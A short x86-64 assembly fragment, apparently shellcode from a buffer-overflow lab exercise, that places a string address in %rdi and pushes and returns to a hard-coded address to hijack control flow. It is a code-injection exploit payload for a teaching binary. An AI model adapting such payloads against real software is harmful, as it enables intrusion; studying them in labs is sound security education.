# String at buffer + 32 = 0x55645408 + 32 = 0x55645428
movq $0x55645428, %rdi
movq $0x555555555c24, %rax
pushq %rax
ret
